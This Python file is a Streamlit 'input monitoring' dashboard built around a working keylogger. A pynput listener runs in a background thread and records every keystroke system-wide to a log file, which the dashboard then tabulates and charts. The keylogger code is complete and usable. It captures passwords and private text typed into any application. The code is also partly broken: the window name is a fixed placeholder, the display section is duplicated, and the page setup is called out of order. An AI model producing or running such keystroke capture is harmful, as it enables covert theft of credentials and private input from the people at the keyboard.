import streamlit as st
import pandas as pd
from datetime import datetime
from pynput import keyboard
import threading
import os

from streamlit_autorefresh import st_autorefresh

LOG_FILE = "logs/keylog.txt"
DATE_FORMAT = "%Y-%m-%d %H:%M:%S"

os.makedirs("logs", exist_ok=True)

# ================= LOGGER =================

def write_log(data):
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(data)
        f.flush()

def trim_log_file():
    try:
        with open(LOG_FILE, "r", encoding="utf-8") as f:
            lines = f.readlines()

        if len(lines) > 1000:   # 🔥 max size
            with open(LOG_FILE, "w", encoding="utf-8") as f:
                f.writelines(lines[-500:])  # keep recent
    except:
        pass

def format_key(key):
    try:
        return key.char
    except AttributeError:
        return f"[{key.name}]"

def on_press(key):
    timestamp = datetime.now().strftime(DATE_FORMAT)
    key_str = format_key(key)

    log_entry = f"{timestamp} | Active Window | {key_str}\n"
    write_log(log_entry)
    trim_log_file()   # 🔥 auto cleanup

def start_logger():
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

# Start logger once
if "logger_started" not in st.session_state:
    threading.Thread(target=start_logger, daemon=True).start()
    st.session_state.logger_started = True

# ================= AUTO REFRESH =================

st_autorefresh(interval=1000, key="fast_refresh")

# ================= DASHBOARD =================

st.set_page_config(page_title="Real-Time Input Monitor", layout="wide")
st.title("📊 Real-Time Input Monitoring System")

def load_logs():
    try:
        with open(LOG_FILE, "r", encoding="utf-8") as f:
            lines = f.readlines()[-200:]   # 🔥 only recent logs
    except:
        return pd.DataFrame(columns=["Time", "Window", "Key"])

    data = []
    for line in lines:
        parts = line.strip().split(" | ")
        if len(parts) == 3:
            data.append(parts)

    return pd.DataFrame(data, columns=["Time", "Window", "Key"])

df = load_logs()
# ================= FILTERS =================

st.sidebar.header("🎯 Filters")

# App filter
apps = df["Window"].unique().tolist()
selected_apps = st.sidebar.multiselect("Select Application", apps, default=apps)

# Key filter
keys = df["Key"].unique().tolist()
selected_keys = st.sidebar.multiselect("Select Keys", keys, default=keys)

# Limit logs
limit = st.sidebar.slider("Number of Logs", 10, 200, 50)

# Apply filters
filtered_df = df[
    (df["Window"].isin(selected_apps)) &
    (df["Key"].isin(selected_keys))
]

# ================= DISPLAY =================

# Metrics
col1, col2, col3 = st.columns(3)
col1.metric("Total Keystrokes", len(filtered_df))
col2.metric("Apps", filtered_df["Window"].nunique())
col3.metric("Keys", filtered_df["Key"].nunique())

# Logs
st.subheader("📝 Filtered Logs")
st.dataframe(filtered_df.tail(limit), use_container_width=True)

# Charts
st.subheader("📱 App Usage")
st.bar_chart(filtered_df["Window"].value_counts())

st.subheader("⌨️ Key Frequency")
st.bar_chart(filtered_df["Key"].value_counts().head(20))

# Metrics
col1, col2, col3 = st.columns(3)
col1.metric("Total Keystrokes", len(df))
col2.metric("Apps", df["Window"].nunique())
col3.metric("Keys", df["Key"].nunique())

# Logs
st.subheader("📝 Live Logs")
st.dataframe(df.tail(50), use_container_width=True)

# Charts
st.subheader("📱 App Usage")
st.bar_chart(df["Window"].value_counts())

st.subheader("⌨️ Key Frequency")
st.bar_chart(df["Key"].value_counts().head(20))